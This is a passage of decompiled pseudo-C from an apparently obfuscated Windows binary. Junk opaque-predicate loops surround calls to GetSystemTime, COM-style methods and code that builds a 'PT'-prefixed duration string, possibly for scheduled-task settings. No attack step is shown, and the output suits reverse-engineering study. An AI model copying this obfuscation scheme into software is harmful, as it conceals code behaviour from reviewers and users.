                                uVar24 = ((uVar20 ^ (uint)&local_7b9) + 0x7b02e040 ^ 0x69cc5f4d) *
                                         0x12cebf0d;
                                uVar23 = uVar24 >> 0x15;
                                if ((uVar24 >> 0x17 & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  uVar23 = uVar20;
                                }
                                (**(code **)(*local_270 + 0x48))(local_270,local_1d0,uVar23);
                                if (((uVar20 ^ (uint)&local_7b9 ^ 0xe16fd786) * -0x3100bb80 >> 0x1d
                                    & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                (*DAT_1400ab508)(local_1d0);
                              }
                              if ((((uVar20 ^ (uint)&local_7b9) + 0xeb52a879 ^ 0x19984294) *
                                   0x57576800 >> 0x1b & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if (((uVar20 ^ (uint)&local_7b9 ^ 0x1cf65b10) * 0x3c252680 >> 0x13 & 1
                                  ) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              GetSystemTime(&local_a8);
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x5f017899;
                              if (((uVar23 * -0x6e804d80 ^ uVar23 * -0x2dd009b >> 0xd) >> 10 & 1) !=
                                  0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if ((((uVar20 ^ (uint)&local_7b9) + 0x3b9213b ^ 0x1610476d) *
                                   0x4b32b800 >> 0xb & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x841abf70;
                              uVar24 = uVar23 + 0x25df9c65;
                              if ((uVar24 + (uVar23 ^ uVar24) * 0x25df9c65 >> 0xd & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              FUN_140003040(&local_a8.wYear,local_58);
                              if ((((uVar20 ^ (uint)&local_7b9) + 0x77e52a10 ^ 0xbaffc198) *
                                   -0x32e51477 >> 0x16 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xa83e43d4;
                              if (((uVar23 * 0x637df580 ^ uVar23 * -0x6f390415 >> 0xd) >> 0xb & 1)
                                  != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x2599837a;
                              if (((uVar23 * 0x20a71c80 ^ uVar23 * -0x53beb1c7 >> 0xd) >> 0xd & 1)
                                  != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if ((((uVar20 ^ (uint)&local_7b9) + 0x3648f375 ^ 0x1ee0f4ea) *
                                   0x28a8079f >> 0x1e & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              local_1d8 = FUN_14006ade0(DAT_1400ab4f0,local_58);
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xc2a6e5d1;
                              uVar24 = uVar23 + 0xbe069299;
                              if ((uVar24 + (uVar23 ^ uVar24) * -0x41f96d67 >> 0x11 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if (local_1d8 != 0) {
                                if (((uVar20 ^ (uint)&local_7b9 ^ 0x84e0ea9d) * -0x6331da80 >> 0x1c
                                    & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xdb47d11;
                                uVar24 = uVar23 + 0xcf1504e5;
                                if ((uVar24 + (uVar23 ^ uVar24) * -0x30eafb1b >> 0x1b & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                if (((uVar20 ^ (uint)&local_7b9 ^ 0x84b82b6e) * -0xbb84345 >> 0x11 &
                                    1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                if ((((uVar20 ^ (uint)&local_7b9) + 0xf538cd56 ^ 0xbe3f9def) *
                                     0x4b0750b9 >> 0x15 & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x262a9475;
                                uVar24 = uVar23 + 0xc46edcf4;
                                uVar23 = (uVar23 ^ uVar24) * -0x3b91230b;
                                if ((uVar24 + uVar23 >> 0x11 & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  uVar23 = uVar20;
                                }
                                (**(code **)(*local_270 + 0x78))(local_270,local_1d8,uVar23);
                                if ((((uVar20 ^ (uint)&local_7b9) + 0xb7074fb7 ^ 0x3ce79abe) *
                                     0x6a84800 >> 0x1b & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x4e645be6;
                                uVar24 = uVar23 + 0x31ae19c9;
                                uVar23 = (uVar23 ^ uVar24) * 0x31ae19c9;
                                if ((uVar24 + uVar23 >> 0x10 & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  uVar23 = uVar20;
                                }
                                (*DAT_1400ab508)(local_1d8,uVar23);
                              }
                              if (((uVar20 ^ (uint)&local_7b9 ^ 0x938233e1) * 0x1c3f9b80 >> 0x17 & 1
                                  ) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              local_258 = (longlong *)0x0;
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x230a79d8;
                              if (((uVar23 * -0x721c680 ^ uVar23 * -0xe0e438d >> 0xd) >> 0xf & 1) !=
                                  0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if (((uVar20 ^ (uint)&local_7b9 ^ 0x6ac54fd) * -0x3214aa80 >> 0x17 & 1
                                  ) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if ((((uVar20 ^ (uint)&local_7b9) + 0x24e4540b ^ 0x51fe450e) *
                                   -0x2f77d800 >> 0xf & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7495d08f;
                              uVar24 = uVar23 + 0x776eaa62;
                              if ((uVar24 + (uVar23 ^ uVar24) * 0x776eaa63 >> 0x11 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xf3d50687;
                              uVar24 = uVar23 + 0x3c7be32f;
                              if ((uVar24 + (uVar23 ^ uVar24) * 0x3c7be32f >> 0xd & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if ((((uVar20 ^ (uint)&local_7b9) + 0x84797a56 ^ 0x7a35a700) *
                                   0x66eab800 >> 0x14 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              local_7b4 = (**(code **)(*local_270 + 0x50))(local_270,&local_258);
                              if ((((uVar20 ^ (uint)&local_7b9) + 0x6d248f7 ^ 0xd83233d2) *
                                   -0x211f84db >> 0x15 & 1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if (((uVar20 ^ (uint)&local_7b9 ^ 0x18d38b69) * -0x7f38b380 >> 0x1c &
                                  1) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if (((uVar20 ^ (uint)&local_7b9 ^ 0x6d5abde) * -0x799e1880 >> 0x19 & 1
                                  ) != 0) {
                                uVar23 = 0;
                                do {
                                  uVar23 = uVar23 + 1;
                                } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                              }
                              if (-1 < local_7b4) {
                                if ((((uVar20 ^ (uint)&local_7b9) + 0xe5cc213b ^ 0xbb7b9362) *
                                     -0x426d3800 >> 0x19 & 1) != 0) {
                                  uVar23 = 0;
                                  do {
                                    uVar23 = uVar23 + 1;
                                  } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                }
                                if (local_258 != (longlong *)0x0) {
                                  uVar23 = uVar20 ^ (uint)&local_7b9;
                                  uVar24 = uVar23 + 0x4d2cfd4d;
                                  if ((uVar24 + (uVar23 ^ uVar24) * 0x4d2cfd4d & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  FUN_140040280((undefined1 *)local_98,0,0x40);
                                  if ((((uVar20 ^ (uint)&local_7b9) + 0x194dcb1e ^ 0xb8ae2914) *
                                       0x1f105800 >> 0xe & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if (((uVar20 ^ (uint)&local_7b9 ^ 0x92aca188) * 0x13cc180 >> 0x17
                                      & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if (((uVar20 ^ (uint)&local_7b9 ^ 0x2c7b1c8a) * -0x3d9fd68f >> 0xd
                                      & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  local_98[0] = L'P';
                                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xc199d5e9;
                                  uVar24 = uVar23 + 0xc671955d;
                                  if ((uVar24 + (uVar23 ^ uVar24) * -0x398e6aa3 >> 0x13 & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x40a968c7;
                                  uVar24 = uVar23 + 0x28b42600;
                                  if ((uVar24 + (uVar23 ^ uVar24) * 0x28b42601 >> 0x1b & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if (((uVar20 ^ (uint)&local_7b9 ^ 0x19838578) * -0x72930880 >>
                                       0x1a & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  local_98[1] = 0x54;
                                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x60778c70;
                                  uVar24 = uVar23 + 0xd704d5ff;
                                  if ((uVar24 + (uVar23 ^ uVar24) * -0x28fb2a01 >> 0xc & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  FUN_140040280((undefined1 *)local_188,0,0x20);
                                  local_294 = local_20c;
                                  local_7a8 = 0;
                                  while( true ) {
                                    if (((uVar20 ^ (uint)&local_7b9 ^ 0x312004ea) * -0x35f780 >>
                                         0x13 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if (((uVar20 ^ (uint)&local_7b9 ^ 0x6c639cce) * 0x31969180 >>
                                         0x18 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    bVar19 = false;
                                    if (local_294 != 0) {
                                      uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x6afa032c;
                                      uVar24 = uVar23 + 0x17331299;
                                      if ((uVar24 + (uVar23 ^ uVar24) * 0x17331299 >> 0x12 & 1) != 0
                                         ) {
                                        uVar23 = 0;
                                        do {
                                          uVar23 = uVar23 + 1;
                                        } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                      }
                                      bVar19 = local_7a8 < 0xf;
                                    }
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x710ee7ba;
                                    uVar24 = uVar23 + 0xdbecfff5;
                                    if ((uVar24 + (uVar23 ^ uVar24) * -0x2413000b >> 0x19 & 1) != 0)
                                    {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if (!bVar19) break;
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x9689025e;
                                    uVar24 = uVar23 + 0xf8b87122;
                                    if ((uVar24 + (uVar23 ^ uVar24) * -0x7478edd >> 4 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    sVar16 = (short)local_7b0;
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x22943091;
                                    uVar24 = uVar23 + 0xf7a5b885;
                                    if ((uVar24 + (uVar23 ^ uVar24) * -0x85a477b >> 0x15 & 1) != 0)
                                    {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    uVar14 = (ushort)&local_7b9 ^ 0x95fc;
                                    uVar15 = (ushort)&local_7b9 ^ 0x6a03;
                                    uVar14 = ((sVar16 + 0x4e9fU ^ 0xffff) & uVar14 |
                                             sVar16 + 0x4e9fU & uVar15) ^
                                             ((sVar16 + 0x4e9fU ^ 0xffff) & uVar14 |
                                             sVar16 + 0x4e9fU & uVar15);
                                    uVar15 = (ushort)local_204 ^ 0x79c3 ^ (ushort)local_204 ^ 0x863c
                                    ;
                                    uVar23 = (uint)&local_7b9 ^ 0x66526636;
                                    uVar24 = uVar20 ^ (uint)&local_7b9 ^ 0x30c603c3;
                                    if (((uVar24 * 0x4fd9ed80 ^ uVar24 * 0x689fb3db >> 0xd) >> 0xc &
                                        1) != 0) {
                                      uVar24 = 0;
                                      do {
                                        uVar24 = uVar24 + 1;
                                      } while (uVar24 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    uVar24 = (uint)&local_7b9 ^ 0x99ad99c9;
                                    uVar23 = ((local_7b0 + 0x851de8ebU ^ 0xffffffff) & uVar23 |
                                             local_7b0 + 0x851de8ebU & uVar24) ^
                                             ((local_7b0 + 0x851de8ebU ^ 0xffffffff) & uVar23 |
                                             local_7b0 + 0x851de8ebU & uVar24);
                                    uVar7 = (ushort)&local_7b9 ^ 0x42c6;
                                    uVar12 = (ushort)uVar23;
                                    uVar6 = uVar12 ^ 0xffff;
                                    uVar13 = (ushort)(uVar23 << 3);
                                    uVar9 = uVar13 ^ 0xffff;
                                    uVar8 = (ushort)&local_7b9 ^ 0xbd39;
                                    uVar23 = (local_7b0 + 0x4207b265U ^ 0xffffffff) &
                                             local_7b0 + 0x4207b265U |
                                             local_7b0 + 0x4207b265U &
                                             (local_7b0 + 0x4207b265U ^ 0xffffffff);
                                    uVar3 = (ushort)&local_7b9 ^ 0x66cc;
                                    uVar10 = (ushort)uVar23;
                                    uVar2 = uVar10 ^ 0xffff;
                                    uVar11 = (ushort)(uVar23 << 5);
                                    uVar5 = uVar11 ^ 0xffff;
                                    uVar4 = (ushort)&local_7b9 ^ 0x9933;
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xbf6f77d3;
                                    uVar24 = uVar23 + 0xb74a643c;
                                    if ((uVar24 + (uVar23 ^ uVar24) * -0x48b59bc3 >> 0x1a & 1) != 0)
                                    {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if ((((uVar20 ^ (uint)&local_7b9) + 0x95bc858a ^ 0x8d93d40c) *
                                         0x7a8c3800 >> 0x1c & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    uVar17 = (ushort)&local_7b9 ^ 0xf370;
                                    uVar18 = (ushort)&local_7b9 ^ 0xc8f;
                                    uVar17 = ((sVar16 + 0x1623U ^ 0xffff) & uVar17 |
                                             sVar16 + 0x1623U & uVar18) ^
                                             ((sVar16 + 0x1623U ^ 0xffff) & uVar17 |
                                             sVar16 + 0x1623U & uVar18);
                                    uVar1 = (uVar17 ^ 0xffff) & 0xdd3b | uVar17 & 0x22c4;
                                    uVar17 = (ushort)&local_7b9 ^ 0x9d3c;
                                    uVar18 = (ushort)&local_7b9 ^ 0x62c3;
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xb1d00d1d;
                                    if (((uVar23 * 0x23f03f80 ^ uVar23 * 0x247e07f >> 0xd) >> 0xf &
                                        1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    local_188[local_7a8] =
                                         ((ushort)(local_294 % 10) | 0x30) +
                                         ((uVar14 ^ -(-0x1d99 - uVar14) ^ 0xffff) & uVar14) +
                                         ((sVar16 + 0xe855U ^ 0xffff) & sVar16 + 0xe855U |
                                         sVar16 + 0xe855U & (sVar16 + 0xe855U ^ 0xffff)) * -0xf8b +
                                         ((sVar16 + 0x334bU ^ 0xffff) & sVar16 + 0x334bU |
                                         sVar16 + 0x334bU & (sVar16 + 0x334bU ^ 0xffff)) * -0x733f +
                                         ((((uVar15 ^ 0xffff) & uVar15) * -2 +
                                           ((uVar6 & uVar7 | uVar12 & uVar8) ^
                                            (uVar9 & uVar7 | uVar13 & uVar8) |
                                           ((uVar6 | uVar9) ^ 0xffff) & (uVar7 | uVar8)) +
                                          ((uVar2 & uVar3 | uVar10 & uVar4) ^
                                           (uVar5 & uVar3 | uVar11 & uVar4) |
                                          ((uVar2 | uVar5) ^ 0xffff) & (uVar3 | uVar4))) -
                                         (((uVar1 ^ 0xffff) & uVar17 | uVar1 & uVar18) ^
                                         (uVar17 & 0x22c4 | uVar18 & 0xdd3b)));
                                    local_294 = local_294 / 10;
                                    local_7a8 = local_7a8 + 1;
                                  }
                                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xb02ddd74;
                                  if (((uVar23 * 0x749c3880 ^ uVar23 * 0x2ae93871 >> 0xd) >> 0xd & 1
                                      ) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  local_7ac = 0;
                                  while( true ) {
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x7d031167;
                                    uVar24 = uVar23 + 0x7e6d5add;
                                    if ((uVar24 + (uVar23 ^ uVar24) * 0x7e6d5add >> 0x14 & 1) != 0)
                                    {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if ((((uVar20 ^ (uint)&local_7b9) + 0xb186b498 ^ 0x68d931a5) *
                                         -0x3d61800 >> 0x12 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if (local_7a8 / 2 <= local_7ac) break;
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x5d5f577d;
                                    uVar24 = uVar23 + 0xe75894c0;
                                    if ((uVar24 + (uVar23 ^ uVar24) * -0x18a76b3f >> 0x1b & 1) != 0)
                                    {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xaac06977;
                                    if (((uVar23 * -0x4299a80 ^ uVar23 * -0x20085335 >> 0xd) >> 7 &
                                        1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if ((((uVar20 ^ (uint)&local_7b9) + 0xa9d592a9 ^ 0xbebe6050) *
                                         0x5f97c800 >> 0x12 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    local_25c = local_188[local_7ac];
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xb4faf14;
                                    uVar24 = uVar23 + 0x6e32b8d0;
                                    if ((uVar24 + (uVar23 ^ uVar24) * 0x6e32b8d1 >> 0x12 & 1) != 0)
                                    {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if ((((uVar20 ^ (uint)&local_7b9) + 0xe5993787 ^ 0x36064105) *
                                         -0x44be800 >> 0x16 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    local_188[local_7ac] = local_188[(local_7a8 + -1) - local_7ac];
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x70824125;
                                    uVar24 = uVar23 + 0xe8aaeb68;
                                    if ((uVar24 + (uVar23 ^ uVar24) * -0x17551497 >> 1 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    local_188[(local_7a8 + -1) - local_7ac] = local_25c;
                                    if ((((uVar20 ^ (uint)&local_7b9) + 0xbc53b8 ^ 0x68aa899e) *
                                         -0x492ec800 >> 0x10 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x62d122a9;
                                    if (((uVar23 * 0x5c269780 ^ uVar23 * 0x6eb84d2f >> 0xd) >> 0x10
                                        & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    local_7ac = local_7ac + 1;
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xaaf7b7f8;
                                    uVar24 = uVar23 + 0xf99ae6d6;
                                    if ((uVar24 + (uVar23 ^ uVar24) * -0x6651929 >> 0x14 & 1) != 0)
                                    {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                  }
                                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x389d7b4c;
                                  if (((uVar23 * 0x6c923480 ^ uVar23 * 0x5cd92469 >> 0xd) >> 0xd & 1
                                      ) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x78aff945;
                                  uVar24 = uVar23 + 0x275682db;
                                  if ((uVar24 + (uVar23 ^ uVar24) * 0x275682db >> 0x10 & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  local_188[local_7a8] = 0;
                                  if (((uVar20 ^ (uint)&local_7b9 ^ 0xe8b85803) * -0x4e9d4280 >>
                                       0x1b & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0x138fe905;
                                  uVar24 = uVar23 + 0xaf51c859;
                                  if ((uVar24 + (uVar23 ^ uVar24) * -0x50ae37a7 >> 0x10 & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  FUN_140002270((longlong)local_98,0x20,(longlong)local_188);
                                  if (((uVar20 ^ (uint)&local_7b9 ^ 0xa113eee8) * -0x78360e80 >>
                                       0x1b & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if ((((uVar20 ^ (uint)&local_7b9) + 0x3ac055d0 ^ 0xcece8a17) *
                                       0x76fe3800 >> 0x19 & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  FUN_140002270((longlong)local_98,0x20,0x1400a8d2e);
                                  local_1e0 = FUN_14006ade0(DAT_1400ab4f0,local_98);
                                  if (((uVar20 ^ (uint)&local_7b9 ^ 0x4aac5b01) * -0x35c0b180 >>
                                       0x15 & 1) != 0) {
                                    uVar23 = 0;
                                    do {
                                      uVar23 = uVar23 + 1;
                                    } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                  }
                                  if (local_1e0 != 0) {
                                    if (((uVar20 ^ (uint)&local_7b9 ^ 0xf03f34b0) * -0x7ee4f480 >>
                                         0x16 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    uVar23 = uVar20 ^ (uint)&local_7b9 ^ 0xf841fab8;
                                    uVar24 = uVar23 + 0x499c9937;
                                    if ((uVar24 + (uVar23 ^ uVar24) * 0x499c9937 >> 0x10 & 1) != 0)
                                    {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if (((uVar20 ^ (uint)&local_7b9 ^ 0x19ce560c) * -0x40399280 >>
                                         0x18 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if ((((uVar20 ^ (uint)&local_7b9) + 0x1e87a8d6 ^ 0x7b20a949) *
                                         0x380cf800 >> 0x16 & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if (((uVar20 ^ (uint)&local_7b9 ^ 0x5f848283) * -0x31009080 >>
                                         0x1e & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    if ((((uVar20 ^ (uint)&local_7b9) + 0xf776835e ^ 0xf643c33) *
                                         -0x6a049800 >> 0xf & 1) != 0) {
                                      uVar23 = 0;
                                      do {
                                        uVar23 = uVar23 + 1;
                                      } while (uVar23 < ((uint)&local_7b9 & 3) + 1);
                                    }
                                    uVar24 = (uVar20 ^ (uint)&local_7b9) + 0x73ecf2a2 ^ 0x97731c47;
                                    uVar23 = uVar24 * -0x1b60111b >> 0x15;
